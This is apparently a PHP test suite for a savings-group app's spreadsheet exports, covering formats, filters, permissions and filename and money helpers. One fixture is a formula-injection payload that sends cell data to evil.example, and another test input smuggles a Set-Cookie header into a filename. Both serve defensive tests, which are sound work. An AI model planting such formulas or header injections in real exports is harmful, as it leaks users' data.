<?php
/**
 * SHEETS_PLAN task 3: every export as .xlsx (default) or .csv through the one
 * shared filter parser (export_parse_request) and export_emit(), on the TEST DB.
 *
 * Fixture group (year 2025): chair (senior_admin), Alice and Bob (members).
 * Payments are keyed by their notes column (p1..p5; p6's note is a formula):
 *   p1 Alice monthly Jan  50.00/50.00   approved  paid 2025-01-10 09:00:00
 *   p2 Alice monthly Feb  50.00/0.05    pending   paid 2025-02-28 23:59:59 (approvedAt NULL)
 *   p3 Alice seed         1000/1000     completed paid 2025-03-01 00:00:00
 *   p4 Bob   monthly Jan  50.00/20.00   rejected  paid 2025-01-15 08:00:00
 *   p5 Bob   service fee  25.00/0.00    unpaid    paidAt NULL
 *   p6 Bob   monthly Mar  50.00/50.00   approved  paid 2025-02-01 00:00:00  note "=HYPERLINK(...)"
 * Loans: L1 Alice approved, requested 2025-01-05; L2 Bob pending (approvedAmount
 * NULL), requested 2025-06-01.
 */

if (PHP_SAPI !== 'cli') {
    http_response_code(403);
    exit('CLI only.');
}

require_once __DIR__ . '/../lib/scenario.php';
require_once __DIR__ . '/../lib/xlsx_reader.php';

$bnXs = new stdClass();

const BN_XS_FORMULA = '=HYPERLINK("https://evil.example/?x="&A1,"x")';

function bn_xs_payment(string $groupId, string $uid, array $c): void
{
    bn_assert_test_group($groupId);
    bn_pdo()->prepare(
        'INSERT INTO payments (paymentId, paymentType, groupId, year, uid, totalAmount, amountPaid, arrears, '
        . 'approvalStatus, dueDate, paidAt, approvedAt, paymentMethod, notes, month, createdAt, updatedAt) '
        . 'VALUES (:id, :type, :g, 2025, :u, :total, :paid, :arrears, :status, \'2025-01-01 00:00:00\', '
        . ':paidAt, :approvedAt, :method, :notes, :month, NOW(), NOW())'
    )->execute([
        ':id' => bin2hex(random_bytes(16)),
        ':type' => $c['type'],
        ':g' => $groupId,
        ':u' => $uid,
        ':total' => $c['total'],
        ':paid' => $c['paid'],
        ':arrears' => $c['arrears'],
        ':status' => $c['status'],
        ':paidAt' => $c['paidAt'],
        ':approvedAt' => $c['approvedAt'] ?? null,
        ':method' => $c['method'] ?? 'cash',
        ':notes' => $c['notes'],
        ':month' => $c['month'] ?? null,
    ]);
}

function bn_xs_ctx(stdClass $c): stdClass
{
    if (isset($c->groupId)) {
        return $c;
    }
    $c->chair = bn_fixture_user('Export chair');
    $c->groupId = bn_fixture_group($c->chair, 'Export scope');
    $c->alice = bn_fixture_member($c->groupId, 'member', 'Alice');
    $c->bob = bn_fixture_member($c->groupId, 'member', 'Bob');
    $g = $c->groupId;

    bn_xs_payment($g, $c->alice, ['type' => 'monthly_contribution', 'month' => 'January', 'total' => '50.00',
        'paid' => '50.00', 'arrears' => '0.00', 'status' => 'approved', 'paidAt' => '2025-01-10 09:00:00',
        'approvedAt' => '2025-01-11 10:00:00', 'notes' => 'p1']);
    bn_xs_payment($g, $c->alice, ['type' => 'monthly_contribution', 'month' => 'February', 'total' => '50.00',
        'paid' => '0.05', 'arrears' => '49.95', 'status' => 'pending', 'paidAt' => '2025-02-28 23:59:59',
        'method' => 'mobile_money', 'notes' => 'p2']);
    bn_xs_payment($g, $c->alice, ['type' => 'seed_money', 'total' => '1000.00', 'paid' => '1000.00',
        'arrears' => '0.00', 'status' => 'completed', 'paidAt' => '2025-03-01 00:00:00',
        'approvedAt' => '2025-03-01 12:00:00', 'method' => 'bank_transfer', 'notes' => 'p3']);
    bn_xs_payment($g, $c->bob, ['type' => 'monthly_contribution', 'month' => 'January', 'total' => '50.00',
        'paid' => '20.00', 'arrears' => '30.00', 'status' => 'rejected', 'paidAt' => '2025-01-15 08:00:00',
        'notes' => 'p4']);
    bn_xs_payment($g, $c->bob, ['type' => 'service_fee', 'total' => '25.00', 'paid' => '0.00',
        'arrears' => '25.00', 'status' => 'unpaid', 'paidAt' => null, 'notes' => 'p5']);
    bn_xs_payment($g, $c->bob, ['type' => 'monthly_contribution', 'month' => 'March', 'total' => '50.00',
        'paid' => '50.00', 'arrears' => '0.00', 'status' => 'approved', 'paidAt' => '2025-02-01 00:00:00',
        'approvedAt' => '2025-02-02 00:00:00', 'notes' => BN_XS_FORMULA]);

    $c->loan1 = bn_fixture_loan_row($g, $c->alice, ['loanNumber' => 'LN-XS1', 'borrowerName' => '[TEST] Alice']);
    $c->loan2 = bn_fixture_loan_row($g, $c->bob, ['loanNumber' => 'LN-XS2', 'borrowerName' => '[TEST] Bob',
        'status' => 'pending', 'approvedAmount' => null]);
    foreach ([[$c->loan1, '2025-01-05 10:00:00'], [$c->loan2, '2025-06-01 10:00:00']] as [$loanId, $at]) {
        $stmt = bn_pdo()->prepare('UPDATE loans SET requestedAt = :r WHERE loanId = :l AND groupId = :g');
        $stmt->execute([':r' => $at, ':l' => $loanId, ':g' => $g]);
        if ($stmt->rowCount() !== 1) {
            throw new LogicException('loan requestedAt fixture matched ' . $stmt->rowCount() . ' rows');
        }
    }
    return $c;
}

/** Call an export and return the downloaded file (asserts a 200 download). */
function bn_xs_download(string $fn, string $uid, array $get, string $label): array
{
    $GLOBALS['__bn_download'] = null;
    bn_call($fn, $uid, $get, [], 200, $label);
    $file = $GLOBALS['__bn_download'];
    bn_assert_true(is_array($file) && is_string($file['bytes'] ?? null), "{$label}: a file was downloaded");
    return $file;
}

/** Expect an error code and that NO file was produced. */
function bn_xs_refused(string $fn, string $uid, array $get, int $code, string $label): array
{
    $GLOBALS['__bn_download'] = null;
    $env = bn_call($fn, $uid, $get, [], $code, $label);
    bn_assert_same(null, $GLOBALS['__bn_download'], "{$label}: no file");
    return $env;
}

/** CSV bytes -> list of rows (arrays of strings), header included. */
function bn_xs_csv(string $bytes): array
{
    $rows = [];
    $fh = fopen('php://temp', 'r+');
    fwrite($fh, $bytes);
    rewind($fh);
    while (($r = fgetcsv($fh, null, ',', '"', '\\')) !== false) {
        $rows[] = $r;
    }
    fclose($fh);
    return $rows;
}

/** Sheet N of an xlsx -> list of rows, each [colLetter => text or <v> value]. */
function bn_xs_sheet(string $bytes, int $n = 1): array
{
    $parts = bn_zip_read($bytes);
    $xml = $parts['xl/worksheets/sheet' . $n . '.xml'] ?? null;
    bn_assert_true(is_string($xml), "sheet{$n}.xml present");
    bn_assert_true(strpos($xml, '<f>') === false && strpos($xml, '<f ') === false, "sheet{$n}: no formula element");
    $doc = new DOMDocument();
    bn_assert_true($doc->loadXML($xml) === true, "sheet{$n}: well-formed");
    $rows = [];
    foreach ($doc->getElementsByTagName('row') as $row) {
        $cells = [];
        foreach ($row->getElementsByTagName('c') as $cell) {
            $col = preg_replace('/\d+$/', '', $cell->getAttribute('r'));
            if ($cell->getAttribute('t') === 'inlineStr') {
                $text = '';
                foreach ($cell->getElementsByTagName('t') as $t) {
                    $text .= $t->textContent;
                }
                $cells[$col] = $text;
            } else {
                $v = $cell->getElementsByTagName('v');
                $cells[$col] = $v->length > 0 ? $v->item(0)->textContent : '';
            }
        }
        $rows[] = $cells;
    }
    return $rows;
}

/** The notes keys (p1..p6) of a payments CSV, sorted. */
function bn_xs_keys(string $csvBytes): array
{
    $rows = bn_xs_csv($csvBytes);
    array_shift($rows);
    $keys = [];
    foreach ($rows as $r) {
        $keys[] = $r[11] === "'" . BN_XS_FORMULA ? 'p6' : $r[11];
    }
    sort($keys);
    return $keys;
}

bn_test('export_payments_xlsx_and_csv_for_admin', function () use ($bnXs) {
    $c = bn_xs_ctx($bnXs);

    // Default format is xlsx.
    $x = bn_xs_download('export_payments', $c->chair, ['groupId' => $c->groupId], 'payments xlsx');
    bn_assert_same(EXPORT_XLSX_MIME, $x['mime'], 'xlsx mime');
    bn_assert_true(preg_match('/^payments-[A-Za-z0-9_-]+-\d{4}-\d{2}-\d{2}\.xlsx$/', $x['filename']) === 1,
        'xlsx filename');
    $rows = bn_xs_sheet($x['bytes']);
    bn_assert_same(7, count($rows), 'xlsx: header + 6 payment rows');
    bn_assert_same('Member', $rows[0]['A'], 'xlsx header A');
    bn_assert_same('Member ID', $rows[0]['M'], 'xlsx header M');
    $byNote = [];
    foreach (array_slice($rows, 1) as $r) {
        $byNote[$r['L']] = $r;
    }
    bn_assert_true(isset($byNote['p2'], $byNote[BN_XS_FORMULA]), 'xlsx: p2 and the formula note present');
    bn_assert_same('0.05', $byNote['p2']['F'], 'xlsx: 0.05 paid as an exact 2-dp number');
    bn_assert_same('49.95', $byNote['p2']['G'], 'xlsx: 49.95 still owed');
    bn_assert_same('2025', $byNote['p2']['C'], 'xlsx: year as int');
    bn_assert_true(strncmp($byNote['p2']['I'], '45716.', 6) === 0, 'xlsx: 2025-02-28 23:59:59 as a date serial');
    bn_assert_true(!isset($byNote['p2']['J']), 'xlsx: NULL approvedAt is an empty cell');
    bn_assert_same($c->alice, $byNote['p2']['M'], 'xlsx: member id');
    bn_assert_true(!isset($byNote['p5']['I']), 'xlsx: NULL paidAt is an empty cell');

    // CSV: byte-identical shape to the old exporter.
    $csv = bn_xs_download('export_payments', $c->chair, ['groupId' => $c->groupId, 'format' => 'csv'], 'payments csv');
    bn_assert_same('text/csv; charset=utf-8', $csv['mime'], 'csv mime');
    bn_assert_true(preg_match('/^payments-[A-Za-z0-9_-]+-\d{4}-\d{2}-\d{2}\.csv$/', $csv['filename']) === 1,
        'csv filename');
    $lines = explode("\n", rtrim($csv['bytes'], "\n"));
    bn_assert_same(7, count($lines), 'csv: header + 6 lines');
    bn_assert_same('Member,"Payment Type",Year,Month,"Amount Due","Amount Paid","Still Owed",Status,'
        . '"Paid On","Approved On",Method,Notes,"Member ID"', $lines[0], 'csv header line');
    bn_assert_true(in_array('"[TEST] Alice",monthly_contribution,2025,February,50.00,0.05,49.95,pending,'
        . '"2025-02-28 23:59:59",,mobile_money,p2,' . $c->alice, $lines, true), 'csv: exact p2 line');
    bn_assert_true(in_array('"[TEST] Bob",service_fee,2025,,25.00,0.00,25.00,unpaid,,,cash,p5,' . $c->bob,
        $lines, true), 'csv: exact p5 line (NULL month/paidAt empty)');
    bn_assert_same(['p1', 'p2', 'p3', 'p4', 'p5', 'p6'], bn_xs_keys($csv['bytes']),
        'csv: every row, formula note guarded with a quote');
});

bn_test('export_payments_filters_return_exact_rows', function () use ($bnXs) {
    $c = bn_xs_ctx($bnXs);
    $cases = [
        'last day inclusive, next midnight out' => [['from' => '2025-02-01', 'to' => '2025-02-28'], ['p2', 'p6']],
        'single day' => [['from' => '2025-01-10', 'to' => '2025-01-10'], ['p1']],
        'from only' => [['from' => '2025-02-02'], ['p2', 'p3']],
        'to only' => [['to' => '2025-01-14'], ['p1']],
        'types' => [['type' => 'seed_money,service_fee'], ['p3', 'p5']],
        'non-payment type' => [['type' => 'loan_repayment'], []],
        'approved includes completed' => [['status' => 'approved'], ['p1', 'p3', 'p6']],
        'pending + rejected' => [['status' => 'pending,rejected'], ['p2', 'p4']],
        'uid Alice' => [['uid' => $c->alice], ['p1', 'p2', 'p3']],
        'uid Bob + approved + monthly' => [['uid' => $c->bob, 'status' => 'approved',
            'type' => 'monthly_contribution'], ['p6']],
        'admin own uid' => [['uid' => $c->chair], []],
        'empty filters = none' => [['from' => '', 'to' => '', 'uid' => '', 'type' => '', 'status' => ''],
            ['p1', 'p2', 'p3', 'p4', 'p5', 'p6']],
        'year still works' => [['year' => '2024'], []],
    ];
    foreach ($cases as $label => [$get, $want]) {
        $file = bn_xs_download('export_payments', $c->chair,
            array_merge(['groupId' => $c->groupId, 'format' => 'csv'], $get), $label);
        bn_assert_same($want, bn_xs_keys($file['bytes']), $label);
    }
    // The xlsx carries the same filtered rows.
    $x = bn_xs_download('export_payments', $c->chair,
        ['groupId' => $c->groupId, 'status' => 'pending,rejected'], 'xlsx filtered');
    bn_assert_same(3, count(bn_xs_sheet($x['bytes'])), 'xlsx filtered: header + 2 rows');
});

bn_test('export_invalid_filters_give_422_and_unknown_uid_404', function () use ($bnXs) {
    $c = bn_xs_ctx($bnXs);
    $g = ['groupId' => $c->groupId];
    $bad = [
        'export_payments' => [
            ['format' => 'pdf'], ['format' => 'XLSX'], ['from' => '2025-02-30'], ['from' => '2025-3-1'],
            ['to' => '25-03-01'], ['from' => '2025-03-02', 'to' => '2025-03-01'], ['type' => 'bogus'],
            ['type' => 'seed_money,bogus'], ['status' => 'unpaid'], ['status' => 'completed'],
            ['type' => ['seed_money']], ['uid' => ['x']], ['from' => '1899-12-31'],
        ],
        'export_loans' => [['type' => 'seed_money'], ['status' => 'approved'], ['format' => 'pdf'],
            ['from' => 'yesterday']],
        'export_members' => [['from' => '2025-01-01'], ['uid' => $c->alice], ['format' => 'ods']],
        'export_report' => [['to' => '2025-01-01'], ['type' => 'penalty'], ['format' => 'json']],
        'export_statement' => [['format' => 'pdf']],
    ];
    foreach ($bad as $fn => $list) {
        foreach ($list as $i => $get) {
            bn_xs_refused($fn, $c->chair, array_merge($g, $get), 422, "{$fn} bad filter #{$i}");
        }
    }
    $env = bn_xs_refused('export_payments', $c->chair, $g + ['uid' => 'test_not_a_member'], 404, 'payments unknown uid');
    bn_assert_same('That member is not in this group.', $env['error'] ?? null, '404 message');
    bn_xs_refused('export_loans', $c->chair, $g + ['uid' => 'test_not_a_member'], 404, 'loans unknown uid');
});

bn_test('export_member_gets_403_on_admin_exports', function () use ($bnXs) {
    $c = bn_xs_ctx($bnXs);
    foreach (['export_payments', 'export_loans', 'export_members', 'export_report'] as $fn) {
        foreach (['xlsx', 'csv'] as $format) {
            bn_xs_refused($fn, $c->alice, ['groupId' => $c->groupId, 'format' => $format], 403, "{$fn} {$format} member");
        }
    }
    bn_xs_refused('export_payments', $c->alice, ['groupId' => $c->groupId, 'uid' => $c->alice], 403,
        'payments: member with own uid is still 403');
    // The member-forced scope the workbook (task 4) will use.
    $pdo = getDbConnection();
    $scope = export_resolve_scope($pdo, $c->groupId, ['uid' => $c->alice, 'role' => 'member'], null);
    bn_assert_same(['groupId' => $c->groupId, 'uid' => $c->alice], $scope, 'member scope forced to own uid');
    $sheet = export_rows_payments($pdo, $scope, []);
    bn_assert_same(3, count($sheet['rows']), 'member scope: only own payment rows');
    $GLOBALS['__bn_first'] = null;
    bn_assert_throws(BnTestResponse::class, function () use ($pdo, $c) {
        export_resolve_scope($pdo, $c->groupId, ['uid' => $c->alice, 'role' => 'member'], $c->bob);
    }, 'member foreign uid refused');
    bn_assert_same(403, $GLOBALS['__bn_first'][0] ?? null, 'member foreign uid is 403');
    $loans = export_rows_loans($pdo, $scope, []);
    bn_assert_same(1, count($loans['rows']), 'member scope: only own loan (borrowerId)');
    bn_assert_same('LN-XS1', $loans['rows'][0][0], 'member scope: own loan number');
    $members = export_rows_members($pdo, $scope, []);
    bn_assert_same(1, count($members['rows']), 'member scope: one roster row');
    bn_assert_same($c->alice, $members['rows'][0][9], 'member scope: own roster row');
});

bn_test('export_loans_members_report_statement_xlsx_and_csv', function () use ($bnXs) {
    $c = bn_xs_ctx($bnXs);
    $g = ['groupId' => $c->groupId];

    // Loans.
    $x = bn_xs_sheet(bn_xs_download('export_loans', $c->chair, $g, 'loans xlsx')['bytes']);
    bn_assert_same(3, count($x), 'loans xlsx: header + 2');
    bn_assert_same('Loan No.', $x[0]['A'], 'loans xlsx header');
    $csv = bn_xs_download('export_loans', $c->chair, $g + ['format' => 'csv'], 'loans csv')['bytes'];
    $lines = explode("\n", rtrim($csv, "\n"));
    bn_assert_same('"Loan No.",Borrower,Principal,"Approved Amount","Term (months)","Total Interest",'
        . '"Total Repayable",Repaid,"Still Owed","Penalties Charged",Status,"Forced Loan","Requested On",'
        . '"Approved On",Purpose,"Loan ID"', $lines[0], 'loans csv header line');
    bn_assert_true(in_array('LN-XS2,"[TEST] Bob",100000.00,,2,0.00,100000.00,0.00,100000.00,0.00,pending,No,'
        . '"2025-06-01 10:00:00",,[TEST],' . $c->loan2, $lines, true), 'loans csv: exact pending line, NULL approved amount empty');
    $f = bn_xs_csv(bn_xs_download('export_loans', $c->chair, $g + ['format' => 'csv', 'uid' => $c->alice],
        'loans uid')['bytes']);
    bn_assert_same(2, count($f), 'loans uid: header + 1');
    bn_assert_same($c->loan1, $f[1][15], 'loans uid: Alice\'s loan only');
    $f = bn_xs_csv(bn_xs_download('export_loans', $c->chair, $g + ['format' => 'csv', 'from' => '2025-05-01'],
        'loans from')['bytes']);
    bn_assert_same(2, count($f), 'loans from: header + 1');
    bn_assert_same($c->loan2, $f[1][15], 'loans from: the June loan only');

    // Members.
    $x = bn_xs_sheet(bn_xs_download('export_members', $c->chair, $g, 'members xlsx')['bytes']);
    bn_assert_same(4, count($x), 'members xlsx: header + 3');
    $csv = bn_xs_csv(bn_xs_download('export_members', $c->chair, $g + ['format' => 'csv'], 'members csv')['bytes']);
    bn_assert_same(['Name', 'Email', 'Phone', 'Role', 'Status', 'Joined On', 'Seed Money Paid',
        'Contributions Up To Date', 'Eligible For Loan', 'Member ID'], $csv[0], 'members csv header');
    bn_assert_same(4, count($csv), 'members csv: header + 3');
    bn_assert_same([$c->chair, $c->alice, $c->bob], array_values(array_intersect(
        [$c->chair, $c->alice, $c->bob], array_column($csv, 9))), 'members csv: all three members');

    // Report: TOTALS is the last CSV row and the xlsx totals row.
    $x = bn_xs_sheet(bn_xs_download('export_report', $c->chair, $g, 'report xlsx')['bytes']);
    bn_assert_same('Name', $x[0]['A'], 'report xlsx header');
    bn_assert_same('TOTALS', $x[count($x) - 1]['A'], 'report xlsx: totals row last');
    $csv = bn_xs_csv(bn_xs_download('export_report', $c->chair, $g + ['format' => 'csv'], 'report csv')['bytes']);
    bn_assert_same(['Name', 'Total Contributed', 'Total Borrowed', 'Interest Paid', 'Loan Balance', 'Arrears',
        'Member ID'], $csv[0], 'report csv header');
    $last = $csv[count($csv) - 1];
    bn_assert_same('TOTALS', $last[0], 'report csv: TOTALS last');
    bn_assert_same('', $last[6], 'report csv: TOTALS member id empty');
    bn_assert_same(count($x), count($csv), 'report: xlsx and csv hold the same rows');

    // Statement: a member exports their own (both formats); admin via uid.
    $csv = bn_xs_download('export_statement', $c->alice, $g + ['format' => 'csv'], 'statement member csv');
    bn_assert_true(preg_match('/^statement-[A-Za-z0-9_-]+-\d{4}-\d{2}-\d{2}\.csv$/', $csv['filename']) === 1,
        'statement csv filename');
    $lines = explode("\n", rtrim($csv['bytes'], "\n"));
    bn_assert_same('Section,Date,Type/Event,Description,Amount,"Running Balance"', $lines[0], 'statement header');
    bn_assert_true(in_array('Contributions,,,"Contributions Total",1050.00,', $lines, true),
        'statement: approved+completed contributions total 1050.00');
    $sx = bn_xs_sheet(bn_xs_download('export_statement', $c->alice, $g, 'statement member xlsx')['bytes']);
    bn_assert_same(count($lines), count($sx), 'statement: xlsx and csv hold the same rows');
    $ax = bn_xs_csv(bn_xs_download('export_statement', $c->chair, $g + ['format' => 'csv', 'uid' => $c->alice],
        'statement admin uid')['bytes']);
    bn_assert_same(count($lines), count($ax), 'statement: admin uid override = the member\'s own rows');
    $axx = bn_xs_sheet(bn_xs_download('export_statement', $c->chair, $g + ['uid' => $c->alice],
        'statement admin uid xlsx')['bytes']);
    bn_assert_same(count($ax), count($axx), 'statement admin: xlsx and csv hold the same rows');
    bn_assert_same('Section', $axx[0]['A'], 'statement admin xlsx header');
    bn_xs_refused('export_statement', $c->alice, $g + ['uid' => $c->bob], 403, 'statement: member foreign uid');
});

bn_test('export_filename_and_money_helpers', function () {
    $name = export_filename('payments', "g\"1\r\nSet-Cookie: a=b; x", 'csv');
    bn_assert_true(preg_match('/^payments-[A-Za-z0-9_-]+-\d{4}-\d{2}-\d{2}\.csv$/', $name) === 1,
        'filename: only safe characters');
    bn_assert_true(strpbrk($name, "\"\r\n ;:=") === false, 'filename: no quote, CR/LF, space or header syntax');
    bn_assert_same(-1230, export_minor('-12.30'), 'export_minor: negative');
    bn_assert_same(5, export_minor('0.05'), 'export_minor: 0.05');
    bn_assert_same(null, export_minor(null), 'export_minor: NULL stays empty');
    bn_assert_same('-12.30', export_csv_value(-1230, 'money'), 'csv money round trip');
    bn_assert_same(null, export_xlsx_when('0000-00-00 00:00:00', 'datetime'), 'zero date -> empty xlsx cell');
    bn_assert_same('2025-01-02 00:00', export_xlsx_when('2025-01-02', 'datetime'), 'bare date -> midnight');
});
